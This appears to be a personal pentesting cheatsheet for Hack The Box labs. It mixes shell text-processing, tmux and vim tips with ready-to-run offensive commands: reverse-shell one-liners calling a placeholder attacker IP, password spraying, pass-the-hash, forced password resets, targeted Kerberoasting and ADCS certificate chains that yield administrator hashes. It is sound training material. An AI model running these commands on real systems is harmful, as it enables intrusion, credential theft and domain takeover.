+++
title = "Cheatsheet"
date = 2026-11-26T12:00:00+00:00
draft = false
tags = ["cheatsheet", "reference"]
categories = ["HTB"]
summary = "Quick-reference commands for HTB — text processing, ffuf, reverse shells, MSSQL, Active Directory, Kerberos/ADCS, vi and tmux."
+++

A living quick-reference of the commands I reach for on HTB boxes — text processing, fuzzing, shells,
Active Directory and ADCS, plus vi/tmux. Replace `$IP`, `$DOMAIN` and credential placeholders as needed.

---

## Text processing / field extraction

**The recurring task: "pull just column X out of this messy output into a clean list."**
Mental model — pick the tool by how the data is split:
- fields split by a **single char** (`:`, `,`, `\`, `/`) → `cut -d'<char>' -f<N>`
- fields split by **whitespace** (any run of spaces/tabs) → `awk '{print $N}'`
- need to **match a pattern inside a line** and grab part of it → `sed -E 's/.../.../' ` or `grep -oP`
- keep only lines that match / don't match → `grep` / `grep -v`

### cut — single-delimiter columns
```bash
cut -d':' -f1 /etc/passwd            # usernames (passwd is colon-separated)
cut -d':' -f1,3,7 /etc/passwd        # fields 1,3,7
cut -d',' -f2 data.csv               # 2nd CSV column
cut -d'\' -f2   # split on a backslash (one backslash; in '' no escaping needed)
```
- `cut` splits on a **literal single char** and treats each one as a boundary (two `::` = an empty field). It does NOT collapse repeated spaces — for whitespace use awk.

### awk — whitespace columns + logic
```bash
awk '{print $2}'                     # 2nd whitespace field ($0 = whole line, NF = field count)
awk '{print $1, $3}'                 # comma in print = space between them
awk -F':' '{print $1}' /etc/passwd   # set a different delimiter with -F
awk -F'\t' '{print $2}'              # tab-separated
awk '/SidTypeUser/ {print $2}'       # only lines matching a pattern, then extract
awk -F: '$3 >= 1000 {print $1}' /etc/passwd   # condition on a field (real users)
awk '{print $NF}'                    # last field, whatever the count
```
- **Always single-quote the program** (`awk '{print $2}'`) — double quotes let the shell eat `$2`.
- awk collapses runs of whitespace automatically, so `$2` is robust to extra spaces.

### awk arrays — count / sum / dedupe across lines
```bash
awk '!seen[$1]++ {print $1}' access.log                          # unique IPs, FIRST-SEEN order (no sort)
awk '{c[$9]++} END {for (s in c) print c[s], s}' access.log | sort -rn     # count per status code
awk '{b[$1]+=$10} END {for (ip in b) print b[ip], ip}' access.log | sort -rn  # total bytes per IP
```
- Shape: `{ arr[GROUP-BY] OP }  END { for (k in arr) print arr[k], k }` — main block fills the notebook, `END` reads it.
- `$9` = a column of the **current line**; the array persists. In `END` there is no current line — `$1` there is just the last line's leftover. Print `k`, not `$1`.
- `++` adds 1; `+= $10` adds that field. `x + $10` on its own computes and **throws the result away**.
- `!seen[k]++` is a *filter* (true only on first sight) — drop it when you want to count every line.

### awk — pass values in, quoted fields, two-file joins
```bash
awk -v ip=10.10.14.23 '$1==ip && $9>=400 {print $9, $7}' access.log   # shell value -> awk var (no $ inside awk)
awk -F'"' '{c[$6]++} END {for (u in c) print c[u], u}' access.log | sort -rn   # tally User-Agents (split on quotes)
awk -F: 'NR==FNR {c[$1]; next} /:::$/ && $4 in c {print $1}' cracked.txt secretsdump.txt   # who did I crack?
```
- `-v` only **defines** the variable — you still have to **use** it in the condition. Sanity-check by counting output lines.
- `-F'"'` turns each quoted chunk into one field. Line ends in `"` → `$NF` is empty, so the UA is also `$(NF-1)`.
- **Join skeleton:** `NR==FNR { load file 1; next }  test { act on file 2 }`. `NR` counts across all input, `FNR` resets per file, so `NR==FNR` is only true while reading file 1. `next` stops file-1 lines falling through.
- `arr[k]` alone creates the key (a set). Membership is **`KEY in ARRAY`** — key from *this* line, array = your lookup set.
- Filter on what a real line **looks like** (`/:::$/`), not on line numbers — headers and footer sections move.
- `sub(/.*\\/, "", $1)` = sed's `s///` on just one field (here: strip `DOMAIN\`). `-v OFS=:` makes `print a, b` join with `:`.

### sed — substitute / extract with regex
```bash
sed 's/old/new/g'                    # replace all
sed -E 's/.*\(([^)]+)\).*/\1/'       # capture text inside parentheses (\1 = group 1)
sed -n '5,10p'                       # print only lines 5-10
sed 's/^[0-9]*: //'                  # strip a leading "1104: " prefix
sed 's/DOMAIN\\//'                   # drop a DOMAIN\ prefix (\\ = one backslash in sed)
```
- **Extract-with-sed skeleton:** `s/ JUNK1 ( KEEP ) JUNK2 /\1/` — the pattern must match the **whole line**; anything it doesn't match survives into the output.
  ```bash
  echo 'MANAGER\Raven (SidTypeUser)' | sed -E 's/[A-Z]+\\([A-Za-z]+).*/\1/'   # -> Raven
  echo 'MANAGER\Raven (SidTypeUser)' | sed -E 's/.*\\([^ ]+).*/\1/'          # same, domain-agnostic
  ```
- In `-E` mode `( )` = **group**, `\( \)` = **literal** paren (plain `sed` without `-E` is the reverse). "invalid reference \1" = you escaped your group away.
- `\\` = literal backslash. A `/` right after it **closes the pattern** → "unknown option to `s'".

### grep — filter, and extract with -oP
```bash
grep PATTERN file                    # pattern FIRST, file SECOND (no cat needed!)
#   grep hanging? you gave a pattern but no file → it's waiting on stdin. Ctrl-C, check arg order.
grep SidTypeUser                     # keep matching lines
grep -v '\$'                         # drop lines containing $ (e.g. machine accounts)
grep -i foo                          # case-insensitive
grep '/bin/bash$'                    # ends with ...   ($ = end anchor, ^ = start anchor)
grep '\.sh$'                         # files ending in .sh — ESCAPE the dot (. = any char), $ = end
grep -oP '(?<=\()\w+(?=\))'          # print ONLY text inside ( ) — Perl lookarounds (?<=)(?=)
grep -oP '(?<=\\)\S+(?= \(SidTypeUser\))'   # lookupsid -> usernames, users only, ONE command
#   lookarounds must sit RIGHT NEXT TO the match — put the whole gap (" (SidType...") inside (?=...)
#   \w = [A-Za-z0-9_] — it drops the $ in SVC_SQL$. Use \S+ ("up to the next space") for names.
grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}'   # extract IPs (group+{3} repeat)
grep -oE '[A-Za-z0-9._-]+@[A-Za-z0-9.-]+' # extract emails
#   a char class matches ONE char — add +/*/{n} for a run: [a-z] -> [a-z]+
#   always single-quote the regex so the shell doesn't eat $ \ * 
# find files by extension on a box:
find / -name '*.sh' 2>/dev/null      # or: ls -la | grep '\.sh$'
```

### sort / uniq / wc / tr
```bash
sort -u                              # sort + dedupe
sort | uniq -c | sort -rn            # count occurrences, most common first
wc -l                                # count lines
tr 'A-Z' 'a-z' < users.txt > users_lower.txt   # lowercase (case matters for pw sprays!)
tr -d '\r'                           # strip carriage returns from Windows output
tr -s ' '                            # squeeze repeated spaces into one
```

### Worked recipes (the ones that keep coming up)
```bash
# lookupsid output: "1104: DOMAIN\Name (SidTypeUser)"  ->  clean username list
lookupsid.py anonymous@$DOMAIN | grep SidTypeUser | awk '{print $2}' | cut -d'\' -f2 > users.txt
#   grep -> only user objects | awk $2 -> DOMAIN\Name (field 2) | cut -> strip DOMAIN\
#   one-command version: grep -oP '(?<=\\)\S+(?= \(SidTypeUser\))'

# cracked NT hashes + secretsdump -> user:pass, appended to my creds file (pure awk)
hashcat -m 1000 nt.hashes --show > cracked.txt          # hash:plaintext
awk -F: -v OFS=: 'NR==FNR {c[$1]=substr($0,34); next}
  /:::$/ && $4 in c {sub(/.*\\/, "", $1); print $1, c[$4]}' cracked.txt secretsdump.txt >> creds
#   substr($0,34) = everything after "<32-char hash>:" -> passwords containing ':' survive
#   sub() strips DOMAIN\ from the username only (cut -d'\' on the whole line breaks if a password has a \)
#   several users, same password = reuse -> spray it. Hash 31d6cfe0d16ae931b73c59d7e0c089c0 = EMPTY password.

# nmap greppable: pull just the open-port numbers
grep -oP '\d+/open' scan.gnmap | cut -d/ -f1 | sort -un | paste -sd,   # -> 22,80,445,...

# extract emails / usernames from a page or file
grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+' page.html | sort -u

# CSV: 3rd column, skip the header row
tail -n +2 data.csv | cut -d',' -f3

# build a numeric wordlist (port fuzzing etc.)
seq 0 65535 > ports.txt        # or inline: -w <(seq 0 65535)
```

---

## tmux — sessions, windows, panes, scrollback

`prefix` = the tmux prefix key (default `Ctrl-b`; many configs remap it). Press prefix, release, then the key.
All bindings below are tmux defaults.

```text
# sessions
tmux new -s htb        new named session        prefix d     detach (shells keep running)
tmux attach -t htb     reattach                 tmux ls      list sessions
prefix $               rename session           prefix s     session/window tree picker

# windows (tabs)
prefix c   new          prefix ,   rename       prefix n / p   next / prev
prefix 0-9 jump to N    prefix w   list/pick    prefix l       last window
prefix &   kill window

# panes (splits)
prefix %   split left|right          prefix "   split top/bottom
prefix <arrow>   move focus          prefix ;   last pane        prefix q   show numbers, press digit
prefix z   zoom pane / unzoom        prefix x   kill pane        prefix { / }   swap panes
prefix Ctrl-<arrow>   resize         prefix space   cycle layouts
prefix !   break pane out to its own window
prefix :join-pane -s <win>           pull a window back in as a pane
```

### Copy mode (scrollback without the mouse)
```text
prefix [          enter copy mode (vi keys need: setw -g mode-keys vi)    q  quit
?word  Enter      search UP — the cursor starts at the bottom, so ? is what you want; / searches DOWN; n = next
F/  t:  w  e      vi motions to place the cursor: back to '/', up-to-before ':', word hops — faster than arrows
Space … Enter     start selection … copy                                 prefix ]  paste
```
- Search is case-sensitive. `Space` straight after a search selects just one character — move to the start first.

### Driving several panes / scripting
```bash
prefix :setw synchronize-panes on      # type once, runs in EVERY pane of the window (several hosts at once) — then: off
tmux send-keys -t %3 'id' Enter        # type into another pane from the CLI (pane ids: tmux list-panes)
tmux capture-pane -p -S - > pane.txt   # dump a pane's entire scrollback to a file (notes / writeups)

# build a layout non-interactively: listener on the left, working shell on the right
tmux new-session -d -s work; tmux split-window -h -t work; tmux send-keys -t work.0 'nc -lvnp 4444' Enter
```

### `~/.tmux.conf` basics
```bash
set -g mouse on                  # click panes, drag borders, wheel-scroll
setw -g mode-keys vi             # vi keys in copy mode
set -g history-limit 100000      # much longer scrollback
# reload without restarting:  prefix :source-file ~/.tmux.conf
```

---

## vi / vim — edit fast on a target

**Modes:** Normal (start here; commands) · Insert (`i` `a` `o`) · Command-line (`:`) · Visual (`v` / `V` / `Ctrl-v`).
**`Esc` always gets you back to Normal.** Stuck? `Esc`, then `:q!` quits without saving.

```text
# move
h j k l          left / down / up / right       w / b       word forward / back
0 / $            line start / end               gg / G      file start / end
:42              go to line 42                  %           jump to matching bracket
/text  n / N     search forward, next / prev    Ctrl-o / Ctrl-i   jump back / forward

# insert
i / a            before / after cursor          o / O       new line below / above
A / I            end / start of line

# delete / change / copy      (c = delete, then drop into Insert)
x                char             dw / cw     word           dd / cc     whole line
D / C            to end of line   yy          yank line      p / P       paste after / before
u / Ctrl-r       undo / redo      .           repeat last change

# save / quit
:w   save        :wq or ZZ   save + quit        :q!   quit, discard changes
:%s/old/new/g    replace everywhere (escape dots: :%s/\.htb/.local/g)
```

### Speaking edits: operator + count + text object
```text
3dd   d2w   c3w   5j            counts multiply any motion/operator
ciw   ci"   ci(   cit           change inside word / quotes / parens / HTML tag — cursor ANYWHERE inside
diw   da"   di{   dap           same objects with d (i = inside, a = around incl. delimiters/space)
ma  then  `a                    set mark a, jump back to it
"ayy  "ap   "0p                 yank into register a, paste it; "0 = last yank (survives deletes)
```

### Bulk edits
```text
qa … q   @a   10@a   @@         record macro into a, replay, replay 10x, repeat last
Ctrl-v  select column  I# Esc   visual block: insert "#" on every selected line (also A, d, r)
:g/TODO/d                       delete every line matching a pattern
:g/pat/normal @a                run macro a on every matching line
:%!sort      :%!jq .            filter the whole buffer through a shell command (u to undo)
:r !id                          insert a command's output into the file
:sort u                         sort lines and drop duplicates
```

---

## ffuf — fuzzing a value inside a captured request

Save the request from Burp to a file, put `FUZZ` where the value goes, then:
```bash
ffuf -request req.txt -request-proto http -w <(seq 0 65535) -fs <baseline_size>
```
- **Don't** also pass `-u` with `-request` — the URL/Host come from the file; `-u` conflicts.
- `-request-proto http` — default is **https**; set it for plain http.
- `FUZZ` must literally appear in the request file or nothing gets fuzzed.
- Always filter: baseline one "miss" response first, then `-fs <size>` (or `-fw`/`-fc`).
  If `-fw 1` nukes everything, the filter's wrong — measure the real miss size and use `-fs`.

---

## Reverse shells (quoting that actually works)

From a Python REPL / Werkzeug console (single line, no multi-line blocks):
```python
import os; os.system('bash -c "bash -i >& /dev/tcp/10.10.14.x/1337 0>&1"')
```
- Key: **single quotes** around the Python string, **double quotes** for the bash `-c` arg. Don't nest same-type quotes.

Quote-free fallback (mkfifo):
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 10.10.14.x 1337 >/tmp/f
```

Listener:
```bash
nc -lvnp 1337
```
Use the **tun0** IP (not the box IP, not 127.0.0.1): `ip a show tun0`.

---

## MSSQL (impacket mssqlclient)

Connect with Windows auth:
```bash
mssqlclient.py $DOMAIN/user:pass@$IP -windows-auth
```
Non-TTY shells break the interactive `SQL>` prompt — if output is blank, run queries one-shot elsewhere, or:
- `enable_xp_cmdshell` then `xp_cmdshell whoami` (needs privilege; often denied)
- **No cmdshell? Read the filesystem instead:** `xp_dirtree C:\inetpub\wwwroot` (lists dirs, no special priv). Files in the IIS web root are then downloadable over HTTP.

If a reverse shell is non-interactive and `mysql>`/`SQL>` gives nothing, run the client non-interactively:
```bash
mysql -u user -p'pass' -e "show databases;"          # MySQL/MariaDB
mysql -u user -p'pass' -e "use db; select * from t;"
```

---

## Active Directory — early moves

```bash
# SMB: null / guest, shares, RID brute
nxc smb $IP -u '' -p '' --shares
nxc smb $IP -u '' -p '' --rid-brute        # user list even when shares are locked
lookupsid.py anonymous@$DOMAIN             # alt RID cycling

# Password spray: username == password (one try per account = lockout-safe)
nxc smb $IP -u users.txt -p users_lower.txt --no-bruteforce --continue-on-success
#   remember: AD usernames are case-INsensitive, passwords are case-SENSITIVE → spray both cases

# Check what a cred can do
nxc winrm $IP -u user -p pass      # (Pwn3d!) = evil-winrm works
nxc ldap  $IP -u user -p pass --users
ldapdomaindump -u 'DOMAIN\user' -p pass $IP   # read domain_users_by_group.html for group membership

# Shell
evil-winrm -i $IP -u user -p pass
evil-winrm -i $IP -u user -H <NTLM_hash>      # pass-the-hash (no password needed)
```

---

## BloodHound ACL-edge → abuse (bloodyAD)

You own a principal and BloodHound shows an outbound edge. Each edge has one matching move.
bloodyAD shape: `bloodyAD -d $DOMAIN -u <you> -p <pw|:NThash> -H $IP <action> <args>`
(`-p ':<hash>'` = pass-the-hash; single-quote `DOMAIN\user` and anything with `$`/`!`).

| BloodHound edge | What it lets you do | bloodyAD |
|---|---|---|
| **WriteSPN** | make target Kerberoastable | `set object <target> servicePrincipalName -v 'cifs/x.$DOMAIN'` |
| **AddSelf / AddMember** | join a group → inherit its rights | `add groupMember <GROUP> <you>` |
| **ForceChangePassword** | reset target's pw (no old pw) | `set password <target> 'NewPass123!'` |
| **GenericAll / GenericWrite** | full control → reset pw, write attrs | `set password <target> 'NewPass123!'` |
| **WriteOwner** | 3-step: own → grant → act (below) | see WriteOwner dance |
| **Owns / WriteDacl** | write yourself an ACE | `add genericAll <target> <you>` |

```bash
# WriteOwner dance (owning ≠ modifying — you get the implicit right to rewrite the DACL):
bloodyAD ... set owner <target> <you>          # 1. become owner  -> "Old owner ... is now replaced"
bloodyAD ... add genericAll <target> <you>     # 2. grant yourself full control
bloodyAD ... set password <target> 'NewPass123!'   # 3. now act      -> "Password changed successfully!"

# --bak on 'set object' prints the restore command — tidy up writes afterwards.
```

## Targeted Kerberoast (WriteSPN)

```bash
bloodyAD ... set object <user> servicePrincipalName -v 'cifs/fake.$DOMAIN'   # write a bogus SPN
impacket-GetUserSPNs -request-user <user> -dc-ip $IP -outputfile h.krb5tgs "$DOMAIN/you:pw"
#   -outputfile avoids shell $-expansion mangling the $krb5tgs$ string (never echo it in "double quotes")
john h.krb5tgs --wordlist=<wordlists>/rockyou.txt         # (or hashcat -m 13100)
bloodyAD ... set object <user> servicePrincipalName -v    # -v with no value = delete the SPN (cleanup)
```
Note: `GetUserSPNs` only roasts accounts that already have an SPN — "No entries found!" means write one first.

## gMSA password read (ReadGMSAPassword edge)

```bash
nxc ldap $DOMAIN -u <you> -p <pw> --gmsa      # prints NTLM: <hash> for the gMSA$ account — usable directly (no cracking)
```
A gMSA's pw is AD-managed in `msDS-ManagedPassword`; reading it = you get the NT hash.

## AD Recycle Bin (deleted / tombstoned objects)

Empty OU you control + a box that hints at "deleted/tomb" → look in the Recycle Bin. Deleted objects are
hidden without the Show-Deleted control, and you must search the `CN=Deleted Objects` container directly:
```bash
bloodyAD ... get search --base 'CN=Deleted Objects,DC=<d>,DC=<tld>' --filter '(objectClass=*)' \
  --attr distinguishedName,sAMAccountName,lastKnownParent -c 1.2.840.113556.1.4.2065
#   (a plain (isDeleted=TRUE) subtree search returns nothing without -c 1.2.840.113556.1.4.2065)
```
`lastKnownParent` tells you which OU it belonged to. Restore from a WinRM shell (AD module) — it goes back
to that parent; if several decoys share a name, only one is right, so restore → inspect → delete → retry:
```powershell
Restore-ADObject -Identity <objectGUID>        # GUID = the bit after CN=name\0ADEL:
Remove-ADObject  -Identity <objectGUID>        # undo a wrong guess (name must be unique)
```

---

## Kerberos clock skew

Symptom: `KRB_AP_ERR_SKEW` / clock errors from certipy/impacket.
```bash
sudo ntpdate $DOMAIN        # sets system clock to DC
```
If the clock keeps reverting (VM host forces guest time), don't fight it — wrap the command:
```bash
faketime -f '+7h' certipy ... -dc-ip $IP     # offset only this command's view of time
```
Tune the offset (`+7h`, `-7h`, `+6h55m`) on a `certipy find` until the skew error clears, then reuse it on every step.

---

## ADCS (certipy) — ESC7 (ManageCA) chain

```bash
certipy find -u user@$DOMAIN -p pass -dc-ip $IP -vulnerable -stdout   # "no templates" line = noise; look for ESCx
# ESC7 = ManageCA right:
certipy ca  -ca <CA> -add-officer user -u user@$DOMAIN -p pass -dc-ip $IP      # 1. self-grant Officer (resets periodically!)
certipy req -ca <CA> -template SubCA -upn administrator@$DOMAIN -u user@$DOMAIN -p pass -dc-ip $IP   # 2. denied, note request ID
certipy ca  -ca <CA> -issue-request <id> -u user@$DOMAIN -p pass -dc-ip $IP    # 3. approve as Officer
certipy req -ca <CA> -retrieve <id> -u user@$DOMAIN -p pass -dc-ip $IP         # 4. -> administrator.pfx
certipy auth -pfx administrator.pfx -dc-ip $IP                                  # 5. PKINIT -> NT hash
# then pass-the-hash: evil-winrm -i $IP -u Administrator -H <hash>
```

### ESC15 — CVE-2024-49019 (v1 template, "enrollee supplies subject")
Schema-v1 template that doesn't pin app policies → inject a Client Authentication policy + set identity to Administrator.
```bash
faketime -f '+4h' certipy req -u user@$DOMAIN -p pass -dc-ip $IP -target dc01.$DOMAIN \
  -ca <CA> -template <v1Template> -upn administrator@$DOMAIN -application-policies 'Client Authentication'
#   -> administrator.pfx   (use faketime to beat clock skew on the auth step)
faketime -f '+4h' certipy auth -pfx administrator.pfx -dc-ip $IP        # PKINIT -> Administrator NT hash
evil-winrm -i $DOMAIN -u administrator -H <hash>
```
(`certipy find ... -vulnerable -stdout` flags `ESC15 : Enrollee supplies subject and schema version is 1.`)

---

## Debugging a failed step (method, not a command)

When a step fails, **isolate one variable and prove the mechanism with known-good input first.**
e.g. file-read/SSRF giving 404? Point it at something you *know* exists (serve your own file, read it back) to confirm the primitive works, *then* attack the real target. Saves hours of guessing which part is broken.
